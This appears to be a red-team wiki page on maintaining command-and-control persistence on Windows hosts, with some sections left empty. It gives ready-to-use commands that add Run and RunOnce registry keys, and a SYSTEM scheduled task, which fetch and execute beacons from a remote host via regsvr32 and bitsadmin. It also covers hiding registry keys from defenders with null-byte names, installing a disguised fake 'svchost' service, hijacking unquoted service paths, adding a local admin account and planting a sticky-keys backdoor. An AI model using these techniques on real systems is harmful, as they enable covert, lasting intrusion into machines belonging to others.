# Persistence Techniques #
This wiki will provide various methods for maintaining C2 persistence on a system. Most of the examples utilize Cobalt Strike payloads due to the simplicity of generating the various payload formats using this tool but the concepts here are intended to be tool agnostic. The commands and tools run in this guide assume privileged access such as Admin prompt without UAC or SYSTEM level access.

## Registry Keys ##

Use the below techniques to add a key to run a one-liner command to any of the following paths:
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
* `HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

**Using CLI with Reg.exe:**
```
reg add "[path to key]" /v "[key name]" /t "[key type]" /F /D "[command or path to executable]"
```

Example: Adding a regsvr32 one-liner to execute a beacon
```
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /V Beacon /t REG_SZ /F /D "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll"
```

**Using PowerShell with New-ItemProperty:**

```
New-ItemProperty -Path "[path to key]" -Name "[name of key]" -Value "[command or path to executable]"
```

Example: Adding a bitsadmin one-liner to execute a beacon

```
New-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" -Name "Beacon" -Value "cmd.exe /c bitsadmin /transfer 9bc7 http://172.16.179.136:80/acc %APPDATA%\9bc7.exe&%APPDATA%\9bc7.exe&del %APPDATA%\9bc7.exe"
```

### Adding Stealth ###

**Fileless One-Liners**

Using fileless techniques reduces the chances that a defender will detect the persistence by running across the file on the filesystem and can make forensics more difficult.

Some examples are mentioned here but the listing here will not be maintained. A list of commands to gain code execution can be found on the code execution page of this wiki.



**Null Byte Key Names**

This technique involves setting the first character of the key name to a null (0x00) byte, causing standard tools such as RegEdit.exe and RegEdt32.exe to be unable to read the key name or value, though an error message will be presented to the user. Command line or script utilities such as `reg query` and `Get-ItemProperty` do not detect the key at all or display an error message. Other tools such as Sysinternals Autoruns can read the value of the key but does not have the capabilities or removing the key.

1. Download the PSReflect-RegHide.ps1 and PSReflect.ps1 scripts from https://gist.github.com/brianreitz/feb4e14bd45dd2e4394c225b17df5741#file-psreflect-reghide-ps1 and https://github.com/jaredcatkinson/PSReflect-Functions.

2. Modify the PSReflect-RegHide.ps1 scripts to provide the registry key with the proper name and value.

3. Upload both files to a directory on the host and execute the PSReflect-RegHide.ps1 script.

Example screenshot with Empire:

![](https://raw.githubusercontent.com/jahawkins/RedTeamTTPs/master/Screen%20Shot%202017-10-16%20at%209.29.05%20PM.png)


## Service DLLs/Exes ##

**Creating a New Service:**

Drop the payload to a path such as `C:\Windows\System32\` and execute the following command:

```
sc create [Service Name] binPath= "[C:\Windows\System32\svchst.exe]" DisplayName= "[svchost.exe]" start= auto
```

**Replacing Executable of Existing Service:**

Find the location of all auto-starting services:

```
wmic service get name,displayname,pathname,starmode | findstr /i "auto"
```

**DLL Injection:**

**Unquoted Service Path:**

Similar to DLL injection, this method will load the backdoor rather than the intended service executable by taking advantage of path searching.

Find services registered with an unquoted path:

```
wmic service get name,displayname,pathname,starmode | findstr /i "auto" | findstr /i /v """
```


## Adding Local Admin ##

```
net user [username] [password] /add
```

```
net localgroup administrators [username] /add
```

## Sticky Keys ##

**There was some struggle with permissions in copying cmd.exe over sethc.exe. This section will be completed at a later date after further testing**

First we have to make sure that we will be able to take advantage of the sticky keys backdoor by enabling RDP on the system:

```
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

Then we have to overwrite the sethc.exe binary with cmd.exe:

```
copy C:\Windows\System32\cmd.exe C:\Windows\System32\sethc.exe
```

https://blogs.technet.microsoft.com/jonathantrull/2016/10/03/detecting-sticky-key-backdoors/

https://fossbytes.com/sticky-key-feature-and-reset-windows-password-using-cmd/

## Web Shell ##


## Office Macro Template ##


## DACLs/Domain Users ##


## Scheduled Tasks ##

```
schtasks /create /tn callback /tr "regsvr32 /s /n /u /i:http://172.16.179.136:80/a scrobj.dll" /sc onstart /ru System
``` 

***

## Additional Resources ##

* <https://gist.github.com/subTee/24c7d8e1ff0f5602092f58cbb3f7d302>